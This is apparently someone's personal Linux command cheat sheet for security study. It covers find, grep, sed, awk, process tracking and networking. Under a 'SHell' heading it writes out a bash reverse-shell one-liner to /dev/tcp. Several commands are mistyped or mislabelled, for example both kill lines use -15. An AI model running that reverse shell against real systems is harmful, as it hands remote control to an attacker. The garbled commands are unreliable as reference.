
| File              | uses           | example          |
| ----------------- | -------------- | ---------------- |
| /bin & /usr/bin   | user comands   | ls, cat , nmap   |
| /sbin & /usr/sbin | sys admin com  | reboot ,fdisk    |
| /etc              | configurations | /etc/pass & host |
| /var              | variables      | /var/log & www   |
| /dev              | device files   | /dev/sda         |


## Finding Files
### find

```bash
# Find a file by name (case insensitive)
find / -iname "secret.txt" 2>/dev/null
find / -iname "scve.sh" 2>/dev/null
# Find files by type
find . -type f  # Only files
find . -type d  # Only directories
# Find files modified in the last 10 minutes (Great for checking persistence)
find /var/www -mmin -10

# PRO TIP: Execute a command on every file found
find . -name "*.jpg" -exec cp {} /tmp/backup/ \;
```

### locate
```bash
locate file
updatedb
```
## Text Manipulation
### grep  
```bash
grep ^p....s               #start with s with 4 lett and ends with s
grep ^pass

grep ^[1-9]                #start with
grep *[a-f]                # include in 
grep -v pass               #exclude pass
grep "pass\|paso\|admin"   # search for mult words
grep -r "password" /etc/   # Recursive: Search all files in a directory
grep -i "admin" file.txt   # Insensitive:  ADMIN, admin
grep -v "error" logs.txt   # Invert: EXCEPT "error"
grep -E "pass|key" file    # Extended: "pass" OR "key"
```
### sed (stream Editor)

```bash
# Syntax: sed 's/find/replace/flags'

# Replace apace with nginx one only
sed 's/apache/nginx/' config.conf
# Replace ALL occurrences (Global flag)
sed 's/apache/nginx/g' config.conf

# Modify the file in-place (Dangerous! Backs up original to .bak)
sed -i.bak 's/False/True/g' settings.py
---------- tr
- tr
	- `cat fuks | tr '-' '_'`
```
### awk
``
```bash
#print first column
awk '{rint $1}' file.txt
#print with delimiter
awk -F ":" '{print $1}' /etc/passwd 
# Pro Move: Print "User: [user]" 
awk -F ":" '{print "User: " $1}' /etc/passwd
```

### cut 
```bash
# Extract the 7th field (shell) from passwd
cut -d ":" -f 7 /etc/passwd

# Extract characters 1 through 5
cut -c 1-5 file.txt

```

- rev      FILE
### Appropos
   search for possible match based on keywords `Search for tools by name`
- ``apropos` partition` will list tools within the match (equivalent to man -k)
- whatis : describe the perpose in one line
- which
	  returns the full path to the  file 
### watch 
```bash
watch -n 0.5 -d command
```

### head & tail
```bash
head -n 10 file.txt
tail -n 10 file.txt
```

  - comm  & diff
  ```bash
  comm scan.a scan.b
  comm -12 scan.a scan.b
  #- the name of col 
  diff 
  ```

- split
```bash
split -l 100 file.txt new_ 
#split every 1000 line 
```

## Processes managing #processes
process ID `PID`
`kill -15 pid   :` Default
`kill -15 pid   :` Force kill
### Background Processes (bg)

we use ampersand `&` to background any command 
	`ping -c 400 localhost > result.txt &`
	 
```bash
disown
nohub
bg 
fg
```
### Monitoring Processes 
- ps with `aux` or `-ef`  and `kill PID` to stop and kill the process 
  
### File Monitoring 
- tail `tail -f /var/file` will continuously updates
-  watch  `watch -n 0.5 -d free`
- df `for hard spaces`
## Tracking a process
```shell
ps aux             #all proccess
#PPID
ps -o ppid= -p 2413    
#PPID Visualizing
pstree -aps 2413      
#investigating the proccess environment
cat /proc/2413/environ | tr '\0' '\n'
 # This shows the process tree with PIDs and usernames
ps -f -p 2413 --forest
```
### Networking #netwroks
[[Nets (DNS, Ports)]]
- netstate -tulpn  showing the running services
- socket i think
  - ss -tulpn
     sudo lsof -i -P -n | grep -i listen

    ### SHell
    ```shell
    bash -c 'exec bash -i &>/dev/tcp/[IP]/[PORT] <&1'
    ```
### Download
- curl  :-o 
- wget
- axel over ftp and http :
  - git 
 (check nakerah lab)

dns
sudo nano /etc/resolv.conf
s
